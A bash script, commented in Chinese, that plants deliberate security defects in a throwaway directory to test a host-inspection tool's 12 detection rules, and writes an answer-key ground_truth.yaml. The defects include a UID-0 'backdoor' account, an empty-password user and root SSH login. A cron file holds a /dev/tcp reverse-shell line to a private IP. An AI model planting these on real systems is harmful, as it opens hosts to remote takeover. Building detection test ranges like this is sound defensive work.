#!/usr/bin/env bash
# 单机目录型靶场：把可被当前 12 条内置规则判出的缺陷，种进任意目录。
#
# 为什么是"目录型"：真机三节点靶场（Kali + Metasploitable + Ubuntu，见 docs/lab.md）
# 需要虚拟机；本脚本只用 --root 这一个目录就能在 WSL / 任意 Linux 上复现同一批缺陷，
# 不需要 root、不碰 /etc，跑完删目录即净。
#
# 用法：
#   bash scripts/seed_lab.sh --root $HOME/inspect-lab                 # ① 植入（写 config + ground_truth）
#   <inspect> baseline accept -c <root>/var/lab/config.yaml ...      # ② 建基线（见脚本输出）
#   bash scripts/seed_lab.sh --root $HOME/inspect-lab --phase tamper  # ③ 制造基线后的篡改
#   <inspect> run -c <root>/var/lab/config.yaml                      # ④ 巡检
#   python scripts/eval_lab.py --db <root>/var/lab/inspect.db \
#                              --truth <root>/var/lab/ground_truth.yaml
#
# 注意：world_writable_sensitive / suid_unexpected 依赖 POSIX 权限位，
# 必须在 Linux（或 WSL）上跑；Windows 上这两条只会产出"未判定"。

set -euo pipefail

ROOT=""
PHASE="seed"
REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"

usage() {
  sed -n '2,24p' "${BASH_SOURCE[0]}" | sed 's/^# \{0,1\}//'
  exit "${1:-0}"
}

while [[ $# -gt 0 ]]; do
  case "$1" in
    --root) ROOT="${2:-}"; shift 2 ;;
    --phase) PHASE="${2:-}"; shift 2 ;;
    -h|--help) usage 0 ;;
    *) echo "未知参数：$1" >&2; usage 1 ;;
  esac
done

if [[ -z "$ROOT" ]]; then
  echo "缺少 --root <目录>" >&2
  usage 1
fi
if [[ "$PHASE" != "seed" && "$PHASE" != "tamper" ]]; then
  echo "--phase 只能是 seed 或 tamper（收到 $PHASE）" >&2
  exit 1
fi

mkdir -p "$ROOT"
ROOT_ABS="$(cd "$ROOT" && pwd)"
LAB="$ROOT_ABS/var/lab"
NOW="$(date -Iseconds)"

if [[ "$PHASE" == "tamper" ]]; then
  TARGET="$ROOT_ABS/etc/lab_target.conf"
  [[ -f "$TARGET" ]] || { echo "先跑 --phase seed（找不到 $TARGET）" >&2; exit 1; }
  if ! grep -q '^tampered=yes$' "$TARGET"; then
    echo 'tampered=yes' >> "$TARGET"
  fi
  echo "[tamper] 已修改 $TARGET（file_integrity 应报修改）"
  exit 0
fi

mkdir -p "$ROOT_ABS/etc/cron.d" "$ROOT_ABS/etc/ssh" "$ROOT_ABS/tmp" "$ROOT_ABS/logs" "$LAB/reports"

# ---------------------------------------------------------------- 账号（U-03 / U-04）
cat > "$ROOT_ABS/etc/passwd" <<'EOF'
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
backdoor:x:0:0::/root:/bin/bash
testuser::1000:1000::/home/testuser:/bin/bash
EOF

cat > "$ROOT_ABS/etc/shadow" <<'EOF'
root:*:19700:0:99999:7:::
daemon:*:19700:0:99999:7:::
nobody:*:19700:0:99999:7:::
backdoor:*:19700:0:99999:7:::
testuser::19700:0:99999:7:::
EOF
chmod 640 "$ROOT_ABS/etc/shadow"

# ---------------------------------------------------------------- SSH 配置（U-05）
cat > "$ROOT_ABS/etc/ssh/sshd_config" <<'EOF'
# lab sshd_config — 故意放开 root 密码登录
PermitRootLogin yes
PermitEmptyPasswords no
PasswordAuthentication no
EOF

# ---------------------------------------------------------------- 定时任务（U-01 / U-07）
cat > "$ROOT_ABS/etc/cron.d/bd" <<'EOF'
* * * * * root bash -i >& /dev/tcp/192.168.96.128/4444 0>&1
EOF
chmod 644 "$ROOT_ABS/etc/cron.d/bd"
chmod 777 "$ROOT_ABS/etc/cron.d"

# ---------------------------------------------------------------- SUID（U-02）
printf '#!/bin/sh\necho lab\n' > "$ROOT_ABS/tmp/bs_payload"
chmod 4755 "$ROOT_ABS/tmp/bs_payload"

# ---------------------------------------------------------------- 完整性目标（U-12）
cat > "$ROOT_ABS/etc/lab_target.conf" <<'EOF'
mode=strict
EOF

# ---------------------------------------------------------------- auth.log（U-13 / U-14）
AUTH_LOG="$ROOT_ABS/logs/auth.log"
: > "$AUTH_LOG"
BASE_TS="$(date -d '-2 minutes' '+%s')"
for i in $(seq 0 11); do
  TS="$(LC_ALL=C date -d "@$((BASE_TS + i * 5))" '+%b %e %H:%M:%S')"
  printf '%s lab-ubuntu sshd[2048]: Failed password for invalid user admin from 192.168.96.129 port %d ssh2\n' \
    "$TS" "$((40000 + i))" >> "$AUTH_LOG"
done
TS_OK="$(LC_ALL=C date -d "@$((BASE_TS + 70))" '+%b %e %H:%M:%S')"
printf '%s lab-ubuntu sshd[2048]: Accepted password for root from 192.168.96.129 port 40100 ssh2\n' "$TS_OK" >> "$AUTH_LOG"

# ---------------------------------------------------------------- nginx access（Web 三条规则）
cp "$REPO_ROOT/tests/fixtures/logs/nginx_access.log" "$ROOT_ABS/logs/nginx_access.log"

# ---------------------------------------------------------------- 巡检配置
cat > "$LAB/config.yaml" <<EOF
# 由 scripts/seed_lab.sh 生成；路径指向本次靶场目录 $ROOT_ABS
tool:
  dry_run: true
engine:
  max_workers: 4
  task_timeout: 30
cache:
  db_path: "$LAB/inspect.db"
targets:
  host: lab-ubuntu
  log_sources:
    - name: auth
      format: syslog
      candidates: ["$ROOT_ABS/logs/auth.log"]
    - name: nginx_access
      format: nginx
      candidates: ["$ROOT_ABS/logs/nginx_access.log"]
  baseline_paths: ["$ROOT_ABS/etc/lab_target.conf"]
  baseline_file: "$LAB/baseline.json"
  whitelist: []
  max_events: 0
rules:
  files:
    - "$REPO_ROOT/rules/builtin.yaml"
    - "$REPO_ROOT/rules/compliance.yaml"
  enabled: []
  disabled: []
  overrides:
    world_writable_sensitive:
      params:
        paths: ["$ROOT_ABS/etc/cron.d", "$ROOT_ABS/etc/passwd", "$ROOT_ABS/etc/shadow"]
    suid_unexpected:
      params:
        roots: ["$ROOT_ABS/tmp"]
    uid_zero_account:
      params:
        passwd_path: "$ROOT_ABS/etc/passwd"
        shadow_path: "$ROOT_ABS/etc/shadow"
    sshd_weak_config:
      params:
        file: "$ROOT_ABS/etc/ssh/sshd_config"
    cron_suspicious:
      params:
        paths: ["$ROOT_ABS/etc/cron.d"]
alert:
  channels: []
report:
  output_dir: "$LAB/reports"
EOF

# ---------------------------------------------------------------- ground truth（expected_rule 用现行规则 ID）
cat > "$LAB/ground_truth.yaml" <<EOF
- id: L-01
  host: lab-ubuntu
  category: permission
  defect: etc/cron.d world writable
  expected_rule: world_writable_sensitive
  match: "cron.d"
  evidence: {file: "$ROOT_ABS/etc/cron.d", mode: "777"}
  seeded_at: "$NOW"
- id: L-02
  host: lab-ubuntu
  category: permission
  defect: unexpected SUID program tmp/bs_payload
  expected_rule: suid_unexpected
  match: "bs_payload"
  evidence: {file: "$ROOT_ABS/tmp/bs_payload", mode: "4755"}
  seeded_at: "$NOW"
- id: L-03
  host: lab-ubuntu
  category: account
  defect: second UID 0 account (backdoor)
  expected_rule: uid_zero_account
  match: "backdoor"
  evidence: {file: "$ROOT_ABS/etc/passwd", account: "backdoor"}
  seeded_at: "$NOW"
- id: L-04
  host: lab-ubuntu
  category: account
  defect: empty password account (testuser)
  expected_rule: uid_zero_account
  match: "testuser"
  evidence: {file: "$ROOT_ABS/etc/shadow", account: "testuser"}
  seeded_at: "$NOW"
- id: L-05
  host: lab-ubuntu
  category: config
  defect: sshd PermitRootLogin yes
  expected_rule: sshd_weak_config
  match: "PermitRootLogin"
  evidence: {file: "$ROOT_ABS/etc/ssh/sshd_config"}
  seeded_at: "$NOW"
- id: L-06
  host: lab-ubuntu
  category: config
  defect: cron reverse shell in etc/cron.d/bd
  expected_rule: cron_suspicious
  match: "cron.d/bd"
  evidence: {file: "$ROOT_ABS/etc/cron.d/bd"}
  seeded_at: "$NOW"
- id: L-07
  host: lab-ubuntu
  category: integrity
  defect: lab_target.conf modified after baseline
  expected_rule: file_integrity
  match: "lab_target.conf"
  evidence: {file: "$ROOT_ABS/etc/lab_target.conf"}
  seeded_at: "$NOW"
- id: L-08
  host: lab-ubuntu
  category: log
  defect: ssh brute force from 192.168.96.129
  expected_rule: ssh_brute_force
  match: "192.168.96.129"
  evidence: {file: "$ROOT_ABS/logs/auth.log"}
  seeded_at: "$NOW"
- id: L-09
  host: lab-ubuntu
  category: log
  defect: root login accepted from 192.168.96.129
  expected_rule: ssh_root_login
  match: "192.168.96.129"
  evidence: {file: "$ROOT_ABS/logs/auth.log"}
  seeded_at: "$NOW"
- id: L-10
  host: lab-ubuntu
  category: web
  defect: web directory scan (Nikto)
  expected_rule: web_scan_detect
  match: "192.168.96.129"
  evidence: {file: "$ROOT_ABS/logs/nginx_access.log"}
  seeded_at: "$NOW"
- id: L-11
  host: lab-ubuntu
  category: web
  defect: SQL injection attempt (sqlmap)
  expected_rule: web_injection
  match: "192.168.96.129"
  evidence: {file: "$ROOT_ABS/logs/nginx_access.log"}
  seeded_at: "$NOW"
- id: L-12
  host: lab-ubuntu
  category: web
  defect: login brute force then success
  expected_rule: web_login_bruteforce
  match: "192.168.96.1"
  evidence: {file: "$ROOT_ABS/logs/nginx_access.log"}
  seeded_at: "$NOW"
EOF

echo "[seed] 靶场目录：$ROOT_ABS"
echo "[seed] 配置：$LAB/config.yaml"
echo "[seed] ground truth：$LAB/ground_truth.yaml（12 条，均为现行规则 ID）"
echo
echo "下一步（在仓库根执行，<inspect> 换成你的启动方式）："
echo "  <inspect> baseline accept -b \"$LAB/baseline.json\" -r \"$ROOT_ABS/etc/lab_target.conf\""
echo "  bash scripts/seed_lab.sh --root \"$ROOT_ABS\" --phase tamper"
echo "  <inspect> run -c \"$LAB/config.yaml\""
echo "  python scripts/eval_lab.py --db \"$LAB/inspect.db\" --truth \"$LAB/ground_truth.yaml\""
